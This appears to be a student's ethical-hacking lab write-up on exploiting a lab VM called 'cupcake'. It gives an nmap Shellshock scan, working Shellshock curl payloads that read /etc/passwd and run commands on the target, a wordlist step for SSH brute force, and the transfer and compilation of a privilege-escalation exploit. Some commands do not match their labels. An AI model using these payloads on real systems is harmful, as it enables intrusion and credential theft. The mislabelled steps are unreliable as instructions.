# Activity 4.1 - Exploiting Cupcake
### Deliverable 1-3
[https://github.com/derekrjohnson/Ethical-Hacking-SEC-355-01/blob/main/scanResults.xml](https://github.com/derekrjohnson/Ethical-Hacking-SEC-355-01/blob/main/scanResults.xml)

### Deliverable 4
![{201E211B-1FAE-4A95-AE5D-0924D9171918}](https://github.com/user-attachments/assets/06118156-1cc2-4067-ba75-338ccdce48c2)

### Deliverable 5
Shell Shock cgi-bin exploit on apache and remote code execution with ssh.

### Deliverable 6
![{2206C657-0112-433F-AD8B-FAFC6341F4EA}](https://github.com/user-attachments/assets/7260712c-1d3a-4fc3-bea9-cac4ddca13b3)

### Deliverable 7
**echo /etc/passwd**
![{793795CF-983B-4A6F-8D08-C4D2491F26C5}](https://github.com/user-attachments/assets/0f1e184e-c266-4c12-b012-fddffc6d3383)

**Code of status cgi**
![{35627CD8-8513-4BB6-B0FA-12122C17BCA2}](https://github.com/user-attachments/assets/6e7c0e38-cd94-456d-b9be-b2de451efb76)

**Ifconfig**
![{78C696EC-3CAD-4B55-8538-FD6D722E4A28}](https://github.com/user-attachments/assets/83dafae0-8c8a-4f1a-8abe-56379ed1852f)

### Deliverable 8
![{0CF66E7F-A72E-4E0B-B615-E1D2ECE59175}](https://github.com/user-attachments/assets/5d845a6e-ebbe-4770-ab23-d3e9b44bded6)

### Deliverable 9
![{E95664F5-C59B-4E5C-BDBE-FA68558E7028}](https://github.com/user-attachments/assets/02a6b3b4-b009-4308-a6dd-7832bdcad0d8)
![{EF210468-F15E-4F93-8C0A-FF8D694CA103}](https://github.com/user-attachments/assets/d699c1a9-8e19-4b4f-8773-08aa212d4d4a)

### Deliverable 10
![image](https://github.com/user-attachments/assets/a86fdce7-f144-4d08-ba82-5095665ac2ca)

### Deliverable 11 

**How you determined the versions of the two services exposed by cupcake**
To determine the two services exposed by cupcake I ran the following nmap command.
```
sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /usr/bin/uname -s" <target ip> -oG exploitOutput.txt
```

**How you dealt with parsing nmap result with nmaptocsv**
I used the following nmaptocsv command to convert the scan results to csv.
```
sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /usr/bin/uname -s" 10.0.5.23 -oG exploitOutput.txt
```

**The techniques you used to invoke remote code execution**
I used the following curl commands to invoke remote code execution.
```
# cat /etc/passwd
curl -H 'User-Agent: () { :; }; echo ; /bin/echo "$(< /etc/passwd)"' http://10.0.5.23/cgi-bin/status

# Code of status cgi
curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat *' bash -s :'' http://10.0.5.23/cgi-bin/status

# ifconfig
curl -H 'User-Agent: () { :; }; echo ; echo ; /sbin/ifconfig' bash -s :'' http://10.0.5.23/cgi-bin/status
```

**The generation of a list of passwords and subsequent ssh bruteforce**
```
cat rockyou.txt | grep samwise > rockYou.txt
```

**Transfer of files using python and wget or any other mechanism you chose**
```
sudo scp 40839.c samwise@<ip>
```

**Compiling and running a privilege escalation exploit (It can be different than the demo!)**
```
# Ran the 40839 C exploit specifying the two linked libraries.
gcc 40839.c -o cow -lpthread -lcrypt
```



